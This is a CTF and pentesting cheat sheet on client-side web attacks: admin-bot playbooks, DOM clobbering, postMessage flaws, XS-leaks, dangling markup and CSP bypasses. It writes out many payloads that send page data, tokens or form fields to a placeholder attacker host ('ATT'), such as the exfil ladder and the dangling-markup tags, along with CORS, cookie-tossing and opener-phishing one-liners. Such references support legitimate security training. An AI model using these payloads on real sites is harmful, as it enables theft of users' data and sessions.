# Client-side beyond XSS — bot playbook, DOM clobbering, postMessage, XS-leaks, dangling markup

Payload files: [scripts/www/bot.html](../../../scripts/www/bot.html) · [scripts/www/xss.js](../../../scripts/www/xss.js) ·
listener [exfil_server.py](../../../scripts/exfil_server.py).
Deep notes: [client-side-authz](../../../03-Web_Pentesting/client-side/client-side-authz/) ·
[postMessage](../../../03-Web_Pentesting/client-side/postmessage/) ·
[PortSwigger DOM](../../../04-portswigger-kb/DOM-based-vulnerabilities/).
Siblings: [xss.md](xss.md) · [css-injection.md](css-injection.md) · [csrf.md](csrf.md) · [prototype-pollution.md](prototype-pollution.md) ·
[advanced XSS + CSP](../../webctf/advanced_xss_csp_cheatsheet.md).

## 1. Admin-bot challenges — read `bot.js` first

| Question | Why it decides the exploit |
|---|---|
| Which URLs may I submit? (regex, `startsWith`, same origin only, `http(s)` only) | Any URL → host your own page. Same-origin only → you need an on-site injection or an open redirect |
| Where is the flag? cookie / localStorage / a page only the admin sees / typed into a form | Cookie + `HttpOnly` → you cannot read it: make the bot **fetch the page and send you the HTML** instead |
| Cookie attributes: `domain`, `httpOnly`, `sameSite`, `secure` | see table below |
| What host does the bot use? (`http://localhost:3000`, `http://web:8080`, public URL) | The cookie is bound to **that** host. Your XSS link must use the same host, not the public hostname |
| How long does it stay? (`waitForTimeout`, `networkidle`) | Slow leaks (CSS, XS-search) need the page kept open; keep a request pending to delay `networkidle` |
| Does it click / type / log in after loading? | Clickjacking, form hijack, `autofocus`+`onfocus`, keylogging via CSS |
| Browser + version, flags (`--no-sandbox`, `--disable-web-security`, extensions) | Old Chrome → known tricks; Firefox bot → different CSS/XS-leak behaviour |
| Does `page.goto` take your string unchanged? | `javascript:`/`file:///flag.txt`/`view-source:`/`chrome://` may be reachable |

| Cookie flag | What still works |
|---|---|
| `HttpOnly` | same-origin `fetch('/flag').then(r=>r.text())` → exfil; CSRF; cookie tossing |
| `SameSite=Lax` (Chrome default when unset) | top-level **GET** navigation carries the cookie (`location=`, `window.open`, link). No cookie on cross-site POST / iframe / fetch |
| `SameSite=Strict` | need a same-**site** foothold: XSS / HTML injection / open redirect on any subdomain or port (site = scheme + registrable domain; port is ignored) |
| `SameSite=None; Secure` | everything cross-site works (classic CSRF, iframes) |
| no `Secure`, bot on `http://` | anything on the network path / any port of the same host shares cookies (cookies ignore ports) |

**Exfil ladder** (first one the CSP allows): `fetch`/`sendBeacon` → `new Image().src` → `<link rel=prefetch>` →
`location = '//ATT/?' + data` (navigation is not restricted by `connect-src`/`img-src`) → `window.open` →
`<meta http-equiv=refresh>` → form submit → WebRTC (`new RTCPeerConnection({iceServers:[{urls:'stun:ATT'}]})`) →
DNS (`<link rel=dns-prefetch href=//data.ATT>`) → store it on the site itself (post a comment as the admin, read it yourself).

Big data: chunk it, or POST with `mode:'no-cors'`. Always `encodeURIComponent(btoa(...))`.

## 2. DOM clobbering (HTML injection, no script)

Named elements become globals / document properties. Checked on Chrome 156 where marked ✔.

```html
<a id=config href="https://ATT/x.js"></a>            <!-- window.config, String(config) = the href -->
<a id=x></a><a id=x name=y href="data:,alert(1)"></a>   <!-- x.y → "data:,alert(1)" ✔ two levels -->
<form id=x><input name=y value=z></form>              <!-- x.y.value = "z" ✔ -->
<form id=x name=x><input id=y name=y value=z></form>   <!-- same, when the code reads window.x by name ✔ -->
<iframe name=x srcdoc="<a id=y href=//ATT>"></iframe>  <!-- x.y via the frame's window (needs load time) -->
<img name=getElementById>  <img name=currentScript>   <!-- document.getElementById / document.currentScript replaced ✔ -->
<form name=forms></form>   <img name=body>            <!-- document.forms ✔, document.body -->
```

- `document.cookie` is **not** clobberable on Chrome 156 ✔ (the real getter still runs) — do not plan around it.
- Typical sinks: `window.CONFIG || {}`, `let url = window.apiBase || '/api'`, `script.src = config.cdn + '/x.js'`,
  `document.currentScript.src`-relative loaders, `if (window.isAdmin)`, library gadgets (search `dom clobbering <library> gadget`).
- Only works for **undeclared** or `var`-less lookups; `let`/`const` globals cannot be clobbered.
- Clobber `attributes`, `nodeName`, `children` etc. inside a `<form>` with `<input name=attributes>` → sanitizers that walk the DOM skip or crash.
- Survives DOMPurify by default? `id` and `name` are allowed unless `SANITIZE_DOM` (on by default: blocks names that collide with DOM properties) / `SANITIZE_NAMED_PROPS`.

## 3. postMessage

Find it: `rg -n "addEventListener\(['\"]message|onmessage|postMessage\("`.

| Flaw | Exploit |
|---|---|
| No origin check | `w = window.open(TARGET); setTimeout(() => w.postMessage(payload, '*'), 1500)` |
| `origin.indexOf('trusted.com') > -1` / `includes` / `startsWith` / `endsWith` | host your page on `trusted.com.ATT`, `ATT/trusted.com`, `eviltrusted.com` |
| Regex without anchors or with unescaped `.` | `trustedXcom.ATT` |
| `e.origin === window.origin` | make both `"null"`: open the target from a **sandboxed iframe** (`sandbox="allow-scripts allow-popups"`); the popup inherits the sandbox → its origin is `null` too |
| `e.source === window.parent/opener` only | be the parent/opener: frame it or open it |
| Sender uses `postMessage(secret, '*')` | open/frame the page and listen: `onmessage = e => leak(e.data)` |
| Data reaches `innerHTML`, `eval`, `location`, `src`, `$(...)` | DOM XSS through the message |
| `JSON.parse(e.data)` then merge | prototype pollution via message |
| `X-Frame-Options` / `frame-ancestors` blocks the iframe | use `window.open` instead (user gesture not needed for bots; popup blocker is usually off in puppeteer) |

Template: block 4 in [bot.html](../../../scripts/www/bot.html). MessageChannel ports and `e.source` null after the sender navigates → see the deep notes.

## 4. XS-leaks (cross-site yes/no oracles)

You cannot read the response, but you can observe a side effect. Typical challenge: admin-only **search** that returns a result when the flag prefix matches.

| Oracle | Observe | Blocked by |
|---|---|---|
| Frame counting | `win.length` after `window.open(url)` | COOP |
| Load vs error | `<script src>` / `<img>` / `<link>` `onload` vs `onerror` (status 2xx vs 4xx, content-type) | `SameSite` cookies, CORP |
| Navigation count | `history.length`, `win.location` throws or not, `about:blank` check after redirect | COOP |
| Timing | `performance.now()` around a `no-cors` fetch or iframe load; make the "hit" slow (ReDoS, big result) | noise only |
| Cache probing | load a sub-resource, then time/`only-if-cached` it | partitioned cache (modern Chrome) |
| `id` focus | `url#hit-id` + `onblur` on your own frame when the target focuses an element | frame protection |
| CSP violation | `securitypolicyviolation` event reveals a cross-origin **redirect target** | — |
| Max redirect / URL length | error only when the hit branch redirects once more / grows the URL | — |
| Scroll-to-text `#:~:text=CTF{a` | lazy-loaded image or `:target` CSS fetches only if text exists | needs user activation in some contexts |
| Connection pool / socket exhaustion | block all but one socket, measure ordering | hard, but works without any script on the target |
| Download / dialog / media size | `win.origin` stays `about:blank` on download; `video.duration`, image `naturalWidth` | — |

Loop template: block 5 and 6 in [bot.html](../../../scripts/www/bot.html). Reference: `xsleaks.dev` and
[xs-leaks.md](../../../03-Web_Pentesting/client-side/client-side-authz/04-origin-and-state/xs-leaks.md).
With HTML injection on the target, combine with [css-injection.md](css-injection.md) (selector → request) for a much stronger oracle.

## 5. Dangling markup (HTML injection, CSP blocks scripts)

```html
<img src='//ATT/?                      <!-- swallows the page up to the next ' and sends it -->
<meta http-equiv=refresh content='0;url=//ATT/?
<base href=//ATT/>                     <!-- every relative <script src> now loads from you (no base-uri in CSP) -->
<form action=//ATT><button>Click</button>       <!-- or hijack an existing form: -->
<button form=existingFormId formaction=//ATT>   <!-- steals CSRF token + fields on submit -->
<input form=existingFormId name=extra value=1>
<textarea>                              <!-- inside a form: captures following HTML as a field value -->
<a href=//ATT/><base target='           <!-- window.name of the opened page = markup up to the next ' -->
<link rel=stylesheet href=//ATT/x.css>  <!-- → CSS injection -->
<iframe src=//ATT name='                <!-- leak via window.name -->
```

- Chrome blocks URLs that contain both a raw `<` and a newline (dangling-markup mitigation) → prefer the `window.name` / `<base target>` variants or `<textarea>`/form capture.
- Nonce stealing: dangling attribute that swallows the next `<script nonce=…>` tag into your element, then reuse the nonce.

## 6. CSP — what to try by policy (detail: [advanced XSS + CSP](../../webctf/advanced_xss_csp_cheatsheet.md))

| Policy has | Try |
|---|---|
| `script-src 'self'` | upload a JS file, JSONP/callback endpoint on the same origin, user-controlled response with a JS-compatible content type, path confusion `/api/echo?x=alert(1)//` |
| allow-listed CDN (`cdnjs`, `jsdelivr`, `unpkg`, `googleapis`) | load an old AngularJS / a JSONP endpoint from it; `unpkg`/`jsdelivr` serve **any npm package or GitHub file** |
| `'unsafe-eval'` | template gadgets (AngularJS, Vue, Alpine: `{{constructor.constructor('alert(1)')()}}`) |
| `'strict-dynamic'` + nonce | script gadget in an allowed library that creates script elements from DOM data; DOM clobbering of loader config |
| nonce reused / predictable / cached page | reuse it; leak it via CSS when the CSP is in a `<meta>` |
| no `base-uri` | `<base href>` hijack |
| no `object-src` / `frame-src` | `<object data>`, `<iframe srcdoc>`, `<iframe src=data:…>` |
| no `form-action` | form hijack exfil |
| `default-src 'self'` only | exfil by navigation, same-site storage, or XS-leak; upload + `'self'` |
| CSP only on some responses | error pages / API routes / static files often have none → frame them (`<iframe src=/404>`) and script the same-origin parent |
| response header injection (CRLF) | a second CSP header can only tighten, never relax; but a CRLF that ends the headers early pushes the real CSP into the body and removes it |

## 7. Other client-side classes — one-liners

- **CSRF**: [csrf.md](csrf.md). JSON without preflight: `enctype=text/plain` form (block 3 in bot.html); method override `?_method=POST`; GET state changes; token not tied to session.
- **CORS**: reflected `Origin` + `Allow-Credentials: true` → read with `fetch(url, {credentials:'include'})`; `null` origin accepted → sandboxed iframe; regex bypass `target.com.ATT`. Only useful when cookies are `SameSite=None` or you are same-site.
- **Client-side path traversal (CSPT)**: `fetch('/api/items/' + id)` with `id=../../admin/delete?x=` → the page makes an authenticated request to a path you choose (CSRF with the victim's headers). Combine with an upload to feed back JSON you control.
- **Open redirect** gadgets: `//ATT`, `/\ATT`, `https:ATT`, `/%09/ATT`, `?next=javascript:alert(1)` when assigned to `location`.
- **Cookie tossing**: from any subdomain set `document.cookie="session=x; domain=.target.com; path=/admin"` → more specific path wins. Overflow the cookie jar to evict an `HttpOnly` cookie, then set yours.
- **Cookie parsing quirks**: quoted values and `$Version` tricks let one cookie swallow the next ("cookie sandwich" → leak `HttpOnly` through a reflection). Search the name.
- **mXSS / sanitizer**: check the DOMPurify version → search `DOMPurify <version> bypass`. Misuse beats version: sanitize → then string-modify, sanitize → `innerHTML` twice, sanitize HTML but insert into SVG/MathML, server-side `jsdom` vs real browser, `RETURN_DOM` vs string.
- **Service worker / cache**: an XSS can register a SW within its path scope and persist; `Cache-Control` on HTML with user data → [cache-attacks.md](cache-attacks.md).
- **iframe tricks**: `<iframe srcdoc>` inherits the parent origin and CSP; `sandbox` without `allow-same-origin` → origin `null`; `<iframe src=URL#frag>` + `onload` count = navigation oracle.
- **`window.opener`**: a page opened with `target=_blank rel=opener` (or `window.open`) can navigate its opener: `opener.location = '//ATT/phish'`.
